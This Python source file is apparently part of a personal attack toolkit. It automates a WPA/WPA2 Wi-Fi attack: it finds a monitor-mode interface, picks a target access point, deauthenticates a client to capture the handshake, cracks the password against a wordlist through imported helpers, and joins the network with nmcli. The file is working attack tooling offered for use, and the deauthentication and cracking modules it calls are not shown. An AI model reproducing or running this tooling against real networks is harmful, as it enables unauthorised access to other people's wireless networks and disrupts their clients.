from deauthentication import deauthentication,get_macs
from  password_generator import gen_pass
from scapy.all import get_if_list
import subprocess
from unittest.mock import patch
path = "networks\\attacks\\Aircrack-ng\\passwords.txt"

"""
this script is designed to automate the process of capturing WPA/WPA2 handshakes and attempting to crack the Wi-Fi password using a dictionary attack. It utilizes the Scapy library for packet manipulation and the Aircrack-ng suite for password verification.

----------------------------------------------
THIS CODE IS FOR LINUX SYSTEMS ONLY. IT RELIES ON THE 'iw' COMMAND TO INTERACT WITH WIRELESS INTERFACES, WHICH IS SPECIFIC TO LINUX.
----------------------------------------------

----------------------------------------------
THIS CODE IS FOR COMPUTERS WITH MONITOR MODE CAPABLE WIRELESS INTERFACES. IT REQUIRES A WIRELESS CARD THAT SUPPORTS MONITOR MODE TO CAPTURE HANDSHAKES.
----------------------------------------------
"""







def print_dic(dic):
    for key in dic:
        print(f"SSID: {dic[key]['ssid']} | BSSID: {key} | Clients: {len(dic[key]['clients'])}")


def get_monitor_interface():#only for linux
    monitor_ifaces = []
    try:
        output = subprocess.check_output(["iw", "dev"], text=True)
        
        current_iface = None
        for line in output.splitlines():
            line = line.strip()
            if line.startswith("Interface"):
                current_iface = line.split()[1]
            elif line.startswith("type monitor") and current_iface:
                monitor_ifaces.append(current_iface)
                
    except FileNotFoundError:
        print("Error: 'iw' command not found. Please ensure you are running this on a Linux system with 'iw' installed.")
        
    return monitor_ifaces


def set_channel(iface, channel):
    try:
        subprocess.run(["iw", "dev", iface, "set", "channel", str(channel)], check=True)
        print(f"[+] Set {iface} to channel {channel}")
    except subprocess.CalledProcessError as e:
        print(f"[-] Error setting channel (ensure the interface exists and you have root privileges): {e}")



class Aircrack:

    def Hack_in(self,mac = None):
        iface = get_monitor_interface()
        if  len(iface) == 0:
            print("[-] No monitor interface found. Please ensure you have a monitor mode interface available.")
            return
        iface = iface[0]  # Use the first monitor interface found
        print(f"[+] Using monitor interface: {iface}") 
        macs = get_macs(iface)
        if not mac or mac not in macs:
            print_dic(macs)
            mac = input("Enter the MAC address of the target network or 0 to first in list: ")
            if mac == "0":
                mac = list(macs.keys())[0]
        set_channel(iface, macs[mac]["channel"])
        cyper_msg = deauthentication().get_cyper_msg(mac, list(macs[mac]["clients"])[0], iface)
        cyper_msg["ssid"] = macs[mac]["ssid"] if cyper_msg["ssid"] == "<UKNOWEN>" else cyper_msg["ssid"]
        password = gen_pass(cyper_msg,path)
        self.connect(password, mac, macs[mac]["ssid"])

            
    def connect(self, password, mac_ap, ssid=None):
        if ssid == "<UKNOWEN>":
            ssid = None
        if ssid:
            cmd = [
                "nmcli",
                "dev",
                "wifi",
                "connect",
                ssid,
                "password",
                password,
                "bssid",
                mac_ap,
            ]
        else:
            cmd = ["nmcli", "dev", "wifi", "connect", mac_ap, "password", password]

        if hasattr(self, "interface") and self.interface:
            cmd.extend(["ifname", self.interface])

        try:
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=15)

            if result.returncode == 0:
                print(f"[+] Connected successfully to {ssid or mac_ap}")
                return True
            else:
                print(f"[-] Connection failed: {result.stderr.strip()}")
                return False

        except subprocess.TimeoutExpired:
            print("[-] Connection timed out.")
            return False


if __name__ == "__main__":
    with patch("subprocess.run") as mock_run:
        mock_run.return_value.returncode = 0
        air = Aircrack()

        print(air.connect("12345678","AA:BB:CC:DD:EE:FF","TestNet",))
        #air.Hack_in()



        

